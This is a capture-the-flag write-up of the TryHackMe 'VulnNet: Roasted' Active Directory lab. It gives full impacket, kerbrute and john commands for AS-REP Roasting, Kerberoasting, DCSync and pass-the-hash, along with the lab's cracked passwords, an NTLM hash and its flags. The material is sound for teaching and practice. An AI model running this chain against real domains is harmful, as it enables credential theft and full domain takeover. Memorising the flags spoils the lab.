# VulnNet: Roasted — TryHackMe Writeup

**Category:** Windows / Active Directory 
**Difficulty:** Easy 
**Primary Vulnerabilities:** AS-REP Roasting → Kerberoasting → Credential Reuse (VBS Logon Script) → DCSync 
**Privilege Escalation:** DCSync (Domain Admin) → Pass-the-Hash

---

## Description

VulnNet Entertainment just deployed a new instance on their network with newly-hired system administrators. As a security-aware company, they've brought in a penetration test to see how well those administrators are actually performing.

---

## Synopsis

VulnNet: Roasted is an Easy-rated Windows Active Directory box that chains together two classic Kerberos weaknesses with a credential-reuse mistake. Anonymous SMB shares leak employee names, which get turned into a username wordlist and validated against Kerberos. One of those users has pre-authentication disabled, enabling an AS-REP Roasting attack that yields a crackable hash and a first foothold. That foothold is then used to Kerberoast a service account, whose cracked password turns out to be too obscure to reuse directly — but a leftover VBScript logon script on `SYSVOL` leaks a second, more useful set of credentials. Those credentials belong to a Domain Admin, and from there a DCSync attack dumps every credential in the domain, including the Administrator NTLM hash, which is used for a final Pass-the-Hash into a SYSTEM-level shell.

---

## Reconnaissance

### Port Scan

```bash
nmap -sC -sV 10.49.149.2
```

![nmap](./assets/nmap.png)

The key ports confirm this is an Active Directory domain controller:

- **88** — Kerberos
- **53** — DNS
- **389** — LDAP
- **139, 445** — SMB

The banner also reveals the domain name, `vulnnet-rst.local`.

### Generating a Hosts File

```bash
nxc smb 10.49.149.2 --generate-hosts-file hosts.txt
```

![hosts](./assets/hosts.png)

```
10.49.149.2     WIN-2BO8M1OE1M1.vulnnet-rst.local vulnnet-rst.local WIN-2BO8M1OE1M1
```

This entry is added to `/etc/hosts` so subsequent Kerberos and LDAP tooling resolves the domain correctly.

---

## Enumeration

### SMB

```bash
smbclient -L \\\\10.49.149.2\\ -N
```

![smbclient](./assets/smbclient.png)

Share listing is allowed anonymously, though anonymous login into most shares is not. Two shares stand out as non-default and worth investigating:

```
VulnNet-Business-Anonymous
VulnNet-Enterprise-Anonymous
```

#### Accessing `VulnNet-Business-Anonymous`

```bash
smbclient //10.49.149.2/VulnNet-Business-Anonymous -U ""
```

![business](./assets/business.png)

```
Business-Manager.txt 
Business-Sections.txt
Business-Tracking.txt
```

All three files are pulled down:

```
smb> mget *
```

![mget1](./assets/mget1.png)

These files leak two employee names:

```
Alexa Whitehat - core business manager
	- cell no. : 1337 0000 7331
Jack Goldenhand - business unrelated proposals
```

#### Accessing `VulnNet-Enterprise-Anonymous`

```bash
smbclient //10.49.149.2/VulnNet-Enterprise-Anonymous -U ""
```

![enterprise](./assets/enterprise.png)

```
Enterprise-Operations.txt           
Enterprise-Safety.txt              
Enterprise-Sync.txt
```

```
smb> mget *
```

![mget2](./assets/mget2.png)

These leak two more names:

```
Tony Skid - core security manager
	- infra uses 128-bit SSL encryption, and create daily backups
	- never disclose data to third-parties without permission

Johhny Leet - in charge of sync of all apps
	- proposals part of agency sales process
	  tie together other softwares, to import contactd from CRM
	  sync manager cell : 7331 000 1337
```

Four names in total:

```bash
Alexa Whitehat
Jack Goldenhand
Tony Skid
Johhny Leet
```

### Turning Names Into Usernames

`username-anarchy` generates common username permutations from full names — exactly what's needed to convert these four names into a wordlist for Kerberos enumeration.

```bash
git clone https://github.com/urbanadventurer/username-anarchy.git
cd username-anarchy 

# Create a symlink in /usr/local/bin 
sudo ln -s $(pwd)/username-anarchy /usr/local/bin/username-anarchy
```

A wrapper script drives it through the most common naming conventions (`firstlast`, `first.last`, `f.last`, initials, etc.), forcing capitalized variants as well since the tool defaults to lowercase-only output:

```bash
#!/bin/bash

if [ -z "$1" ]; then
    echo "Usage: $0 <input_file> [output_file]"
    exit 1
fi

INPUT_FILE="$1"
OUTPUT_FILE="${2:-users.txt}"

if [ ! -f "$INPUT_FILE" ]; then
    echo "Error: Input file '$INPUT_FILE' not found."
    exit 1
fi

echo "Generating usernames (WITH CAPITALS) from '$INPUT_FILE'..."
> "$OUTPUT_FILE"

# CRITICAL: We add '-C false' to EVERY command to enable capital letters.
# Without this, the tool forces everything to lowercase.

echo "[1/5] Generating Full Name variations..."
username-anarchy -i "$INPUT_FILE" -C false -F "%f%l" >> "$OUTPUT_FILE"      # alexawhitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%F%L" >> "$OUTPUT_FILE"      # AlexaWhitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%f.%l" >> "$OUTPUT_FILE"     # alexa.whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%F.%L" >> "$OUTPUT_FILE"     # Alexa.Whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%f_%l" >> "$OUTPUT_FILE"     # alexa_whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%F_%L" >> "$OUTPUT_FILE"     # Alexa_Whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%f-%l" >> "$OUTPUT_FILE"     # alexa-whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%F-%L" >> "$OUTPUT_FILE"     # Alexa-Whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%l.%f" >> "$OUTPUT_FILE"     # whitehat.alexa
username-anarchy -i "$INPUT_FILE" -C false -F "%L.%F" >> "$OUTPUT_FILE"     # Whitehat.Alexa

echo "[2/5] Generating Initial + Lastname variations..."
username-anarchy -i "$INPUT_FILE" -C false -F "%i.f%l" >> "$OUTPUT_FILE"    # awhitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%i.F%L" >> "$OUTPUT_FILE"    # AWhitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%i.f.%l" >> "$OUTPUT_FILE"   # a.whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%i.F.%L" >> "$OUTPUT_FILE"   # A.Whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%i.f_%l" >> "$OUTPUT_FILE"   # a_whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%i.F_%L" >> "$OUTPUT_FILE"   # A_Whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%i.f-%l" >> "$OUTPUT_FILE"   # a-whitehat
username-anarchy -i "$INPUT_FILE" -C false -F "%i.F-%L" >> "$OUTPUT_FILE"   # A-Whitehat  <-- Gets you A-Whitehat

echo "[3/5] Generating Firstname + Initial variations..."
username-anarchy -i "$INPUT_FILE" -C false -F "%f%i.l" >> "$OUTPUT_FILE"    # alexaw
username-anarchy -i "$INPUT_FILE" -C false -F "%F%i.L" >> "$OUTPUT_FILE"    # AlexaW
username-anarchy -i "$INPUT_FILE" -C false -F "%f.%i.l" >> "$OUTPUT_FILE"   # alexa.w
username-anarchy -i "$INPUT_FILE" -C false -F "%F.%i.L" >> "$OUTPUT_FILE"   # Alexa.W
username-anarchy -i "$INPUT_FILE" -C false -F "%f_%i.l" >> "$OUTPUT_FILE"   # alexa_w
username-anarchy -i "$INPUT_FILE" -C false -F "%f-%i.l" >> "$OUTPUT_FILE"   # alexa-w

echo "[4/5] Generating Lastname + Firstname/Initial variations..."
username-anarchy -i "$INPUT_FILE" -C false -F "%l%f" >> "$OUTPUT_FILE"      # whitehatalexa
username-anarchy -i "$INPUT_FILE" -C false -F "%L%F" >> "$OUTPUT_FILE"      # WhitehatAlexa
username-anarchy -i "$INPUT_FILE" -C false -F "%l.%f" >> "$OUTPUT_FILE"     # whitehat.alexa
username-anarchy -i "$INPUT_FILE" -C false -F "%L.%F" >> "$OUTPUT_FILE"     # Whitehat.Alexa
username-anarchy -i "$INPUT_FILE" -C false -F "%l-%i.f" >> "$OUTPUT_FILE"   # whitehat-a
username-anarchy -i "$INPUT_FILE" -C false -F "%L-%i.F" >> "$OUTPUT_FILE"   # Whitehat-A

echo "[5/5] Generating Initials Only..."
username-anarchy -i "$INPUT_FILE" -C false -F "%i.f%i.l" >> "$OUTPUT_FILE"  # aw
username-anarchy -i "$INPUT_FILE" -C false -F "%i.F%i.L" >> "$OUTPUT_FILE"  # AW  <-- Gets you AW
username-anarchy -i "$INPUT_FILE" -C false -F "%i.l%i.f" >> "$OUTPUT_FILE"  # wa
username-anarchy -i "$INPUT_FILE" -C false -F "%i.L%i.F" >> "$OUTPUT_FILE"  # WA

# Cleanup: Remove duplicates and any lines with errors (containing '%')
echo "Cleaning up..."
sort -u "$OUTPUT_FILE" | grep -v "%" > "$OUTPUT_FILE.tmp" && mv "$OUTPUT_FILE.tmp" "$OUTPUT_FILE"

TOTAL=$(wc -l < "$OUTPUT_FILE")
echo "Done! Generated $TOTAL unique usernames in '$OUTPUT_FILE'."     
```

![username-generator](./assets/username-generator.png)

### Validating Usernames Against Kerberos

`kerbrute` is fetched and placed on `PATH`:

```bash
cd ~/Downloads
mv kerbrute_linux_amd64 kerbrute
chmod +x kerbrute
sudo mv kerbrute /usr/local/bin
```

Kerberos pre-authentication responses reveal which candidate usernames actually exist in the domain — a valid username returns a distinct response from an invalid one, without needing a correct password:

```bash
kerbrute userenum users.txt --dc 10.48.135.100 -d vulnnet-rst.local -o kerbrute_results.txt
```

8 valid usernames were confirmed this way.

![kerbrute](./assets/kerbrute.png)

Cleaned down to just the usernames:

```bash
grep "VALID USERNAME" kerbrute_results.txt | awk '{print $NF}' > clean_usernames.txt
```

![usernames](./assets/usernames.png)

---

## Initial Access

### Phase 1: AS-REP Roasting

> **What is AS-REP Roasting?**
> 
> In a normal Kerberos login, a user first proves they know their password by encrypting a timestamp with a key derived from it (this is "pre-authentication"). Only once the DC decrypts that timestamp correctly does it issue a TGT (Ticket Granting Ticket).
> 
> Some accounts have the **`DONT_REQUIRE_PREAUTH`** flag set — usually by misconfiguration, sometimes for legacy compatibility. For these accounts, the DC skips that proof-of-knowledge step entirely: **anyone** can request a TGT for the account by username alone, no password required up front. The DC still encrypts the returned TGT material with a key derived from the account's password hash — so while requesting it needs nothing, decrypting it does. This means the ticket can be captured and cracked **offline**, with no further interaction with the DC needed and no failed-login lockouts triggered along the way.
> 
> This is why enumerating valid usernames first (via `kerbrute`) matters here — AS-REP Roasting only works against accounts that both exist and have this flag set, and blindly guessing usernames against Kerberos wastes requests and risks detection.

Among the confirmed usernames, `t-skid` has the **"Do not require Kerberos pre-authentication"** flag set on its account. With this flag enabled, the Domain Controller will hand back an encrypted TGT to anyone who asks for it under that username — no password needed up front — because the DC skips the normal pre-authentication check that would otherwise require proving knowledge of the password first. That encrypted blob can then be cracked offline.

```bash
impacket-GetNPUsers vulnnet-rst.local/ -dc-ip 10.48.135.100 -usersfile clean_usernames.txt -format hashcat -outputfile asrep_hashes.txt 
```

![as-rep](./assets/as-rep.png)

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt asrep_hashes.txt
```

![john1](./assets/john1.png)

**Result:** valid domain credentials — `t-skid : tj072889*` — providing a first foothold in the domain.

---

### Phase 2: Kerberoasting

> **What is Kerberoasting?**
> 
> Any service that runs under a domain account (a SQL service, a web app pool, a backup agent) registers a **Service Principal Name (SPN)** in AD so clients can locate and authenticate to it. Kerberos allows **any authenticated domain user** — not just clients of that specific service — to request a service ticket (TGS) for an SPN, by design: this is normal, expected Kerberos behavior, not a bug.
> 
> The catch is how that ticket is encrypted: the DC encrypts it with a key derived from the **service account's own password hash**. Historically, and still by default in many environments, that encryption uses **RC4-HMAC**, a fast and weak algorithm — the `23` etype seen in the hash format is exactly this. Because the requesting user already gets a valid, correctly-formed ticket back, they can take it offline and brute-force/dictionary-attack the encryption key, i.e. the service account's password, with no further contact with the DC and no lockout risk.
> 
> The practical implication: **any domain user, even a low-privilege one, can attempt to crack the password of every service account in the domain** — and service accounts are disproportionately likely to have weak, rarely-rotated passwords because they're set once during deployment and often forgotten.

With `t-skid`'s credentials in hand, the next move is to request service tickets for any account running a service with a registered SPN — precisely what Kerberoasting targets.

```bash
impacket-GetUserSPNs 'vulnnet-rst.local/t-skid:tj072889*' -dc-ip 10.48.157.64 -request -outputfile kerberoast_hashes.txt   
```

![kerberoast](./assets/kerberoast.png)

```bash
cat kerberoast_hashes.txt
```

![kerb-hash](./assets/kerb-hash.png)

The account `enterprise-core-vn` is returned as Kerberoastable because it is configured as a service account with a registered SPN. Any authenticated domain user can request a service ticket for it, and the DC returns that ticket encrypted with the account's own password hash — using the weak RC4-HMAC scheme (the `23` in the hash format), which is crackable offline. This differs from AS-REP Roasting: instead of exploiting a missing pre-authentication check, it abuses the default Kerberos behavior that allows any user to request service tickets for SPN-bearing accounts.

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt kerberoast_hashes.txt
```

![john3](./assets/john3.png)

```
ry=ibfkfv,s6h,
```

### Pitfall: Cracked Creds Don't Grant Access

```bash
nxc smb 10.48.157.64 -u '$enterprise-core-vn' -p 'ry=ibfkfv,s6h,'
```

![smb](./assets/smb.png)

```bash
evil-winrm -u '$enterprise-core-vn' -p 'ry=ibfkfv,s6h,' -i 10.48.157.64
```

![winrm](./assets/winrm.png)

Neither SMB nor WinRM authentication succeeds with these creds — the cracked service account password doesn't unlock further access directly, so enumeration continues from a different angle.

### Pivoting via `SYSVOL`

```bash
smbclient -L \\\\10.48.157.64\\ -U '$enterprise-core-vn'
```

`SYSVOL` is listed and accessible. Inside its scripts folder is a `.vbs` logon script — a common place for administrators to accidentally leave hardcoded credentials, since logon scripts are replicated to every domain-joined machine and are rarely audited for secrets.

![sysvol](./assets/sysvol.png)

```
strUserNTName = "a-whitehat"
strPassword = "bNdKVkjv3RR9ht"
```

![creds](./assets/creds.png)

**Lesson:** when a cracked credential doesn't pan out, checking `SYSVOL`/`NETLOGON` scripts is a high-value next step on AD boxes — these directories are world-readable to any domain-authenticated (and sometimes any) user, and administrators routinely embed plaintext credentials in logon scripts for automation.

### Validating `a-whitehat`

```bash
nxc smb 10.49.142.56 -u a-whitehat -p 'bNdKVkjv3RR9ht'
```

![validation](./assets/validation.png)

The `Pwn3d!` indicator confirms full administrative access with these credentials.

```bash
impacket-psexec vulnnet-rst.local/a-whitehat:bNdKVkjv3RR9ht@10.49.142.56
```

![psexec](./assets/psexec.png)

`psexec` takes noticeably long to land a shell; `wmiexec` is used instead as a faster alternative:

```bash
impacket-wmixec vulnnet-rst.local/a-whitehat:bNdKVkjv3RR9ht@10.49.142.56
```

A shell as `a-whitehat` is obtained.

![wmiexec](./assets/wmiexec1.png)

**User flag:**

![user-flag](./assets/user-flag.png)

```
THM{726b7c0baaac1455d05c827b5561f4ed}
```

---

## Privilege Escalation

BloodHound wasn't run earlier in the enumeration flow — worth doing now to visually confirm what `a-whitehat`'s privileges actually look like.

```bash
bloodhound-python -c all -d  vulnnet-rst.local -u a-whitehat -p 'bNdKVkjv3RR9ht' -ns  10.49.142.56 --zip
```

![bloodhound](./assets/bloodhound.png)

BloodHound CE via Docker:

```bash
mkdir bhce && cd bhce
curl -L https://ghst.ly/getbhce -o docker-compose.yml
sudo docker-compose up
```

The generated admin password from the container logs is used with the `admin` username at `http://localhost:8080/ui/login`. The zip file is uploaded through the UI.

![upload](./assets/upload.png)

Searching for `a-whitehat` confirms membership in **Domain Admins**:

![member-of](./assets/member-of.png)

### DCSync

> **What is a DCSync attack?**
> 
> Domain Controllers replicate data between each other constantly, using the **Directory Replication Service Remote Protocol (MS-DRSR)**, so every DC in a domain stays in sync. A DC accepts replication requests from any account holding two specific AD permissions: **`DS-Replication-Get-Changes`** and **`DS-Replication-Get-Changes-All`**. These are granted by default to Domain Admins, Enterprise Admins, and the DCs themselves.
> 
> A DCSync attack abuses this legitimate replication channel: rather than compromising a DC directly, the attacker simply authenticates as an account that already holds those two permissions (here, `a-whitehat`, a Domain Admin) and asks a real DC to "synchronize" data with them — as if the attacker's machine were another DC. The real DC has no way to distinguish this from a legitimate replication partner, so it complies, handing over the full NTDS credential database: every user's NTLM hash, and critically, the **`krbtgt`** hash that underpins all Kerberos ticket issuance in the domain (which is what makes Golden Ticket persistence possible afterward).
> 
> The key takeaway: DCSync doesn't need to touch the DC's filesystem or run code on it at all — it only needs an account with replication rights, which is exactly why reaching Domain Admin (as happened here via the SYSVOL credential leak) is treated as "game over" the moment it's confirmed in BloodHound.

Since `a-whitehat` already holds Domain Admin rights, the most direct path forward is a **DCSync attack**: impersonating a Domain Controller to request full replication of every account's credential material.

```bash
impacket-secretsdump -just-dc-ntlm vulnet-rst.local/a-whitehat:bNdKVkjv3RR9ht@10.48.186.223
```

![secretsdump](./assets/secretsdump.png)

The Administrator NTLM hash is obtained: `c2597747aa5e43022a3a3049a3c3b09d`

### Pass-the-Hash to Full Domain Compromise

> **What is Pass-the-Hash?**
> 
> Windows authentication protocols like NTLM don't actually need the plaintext password at any point in the authentication exchange — they need the **NTLM hash** of that password, because that's what the challenge-response calculation is built on. This means that if an attacker already has an account's NTLM hash (say, from a DCSync dump), they can authenticate as that account directly, supplying the hash in place of a password, without ever knowing or needing the real plaintext.
> 
> This is precisely why NTLM hashes are treated as equivalent to plaintext passwords from a security standpoint — "just a hash" is misleading, since the hash alone is sufficient to fully authenticate.

With the Administrator hash in hand, no plaintext password is needed to gain a fully privileged shell anywhere in the domain, including the DC itself:

```bash
impacket-wmiexec administrator@10.48.186.223 -hashes :c2597747aa5e43022a3a3049a3c3b09d 
```

![wmiexec2](./assets/wmiexec2.png)

**System flag:**

![system-flag](./assets/system-flag.png)

```
THM{16f45e3934293a57645f8d7bf71d8d4c}
```

**Machine pwned.**

![poc](./assets/poc.png)

---

## Pitfalls and Lessons Learned

|Pitfall|Root Cause|Fix|
|---|---|---|
|`username-anarchy` outputs only lowercase by default|The tool normalizes case unless told otherwise|Pass `-C false` on every invocation to preserve capitalized variants (some environments expect `Firstname.Lastname` casing)|
|Cracked Kerberoast password for `enterprise-core-vn` doesn't authenticate over SMB or WinRM|The account's password is valid but the account itself has no meaningful access rights on those services|Don't assume a cracked hash is a dead end — pivot to other readable resources (SYSVOL/NETLOGON) rather than retrying the same protocol|
|Domain Admin credentials found in a `.vbs` logon script on `SYSVOL`|Logon scripts are world-readable to domain-authenticated users and are a common (and easily overlooked) place to hardcode credentials for automation|Always check `SYSVOL`'s `scripts` folder once any domain-authenticated access is available — it's frequently a higher-value target than the account that got you there|
|`impacket-psexec` is slow to establish a shell|`psexec` writes and starts a service binary remotely, which adds overhead in some environments|Prefer `impacket-wmixec` for faster shell access once valid privileged credentials are confirmed|

---

## Summary Table

|Stage|Technique|Tool(s)|
|---|---|---|
|Recon|Port/service enumeration, hosts-file generation|`nmap`, `nxc`|
|Initial enumeration|Anonymous SMB share access, employee name harvesting|`smbclient`|
|Username generation|Name-to-username permutation, Kerberos pre-auth validation|`username-anarchy`, `kerbrute`|
|Initial foothold|AS-REP Roasting against a pre-auth-disabled account|`impacket-GetNPUsers`, `john`|
|Lateral movement|Kerberoasting an SPN-bearing service account, SYSVOL credential leak|`impacket-GetUserSPNs`, `john`, `smbclient`|
|Foothold access|Validating and using Domain Admin credentials found in a logon script|`nxc`, `impacket-psexec`, `impacket-wmiexec`|
|Domain mapping|Confirming Domain Admin group membership|`bloodhound-python`, BloodHound CE|
|Privilege escalation|DCSync, pass-the-hash|`impacket-secretsdump`, `impacket-wmiexec`|

---
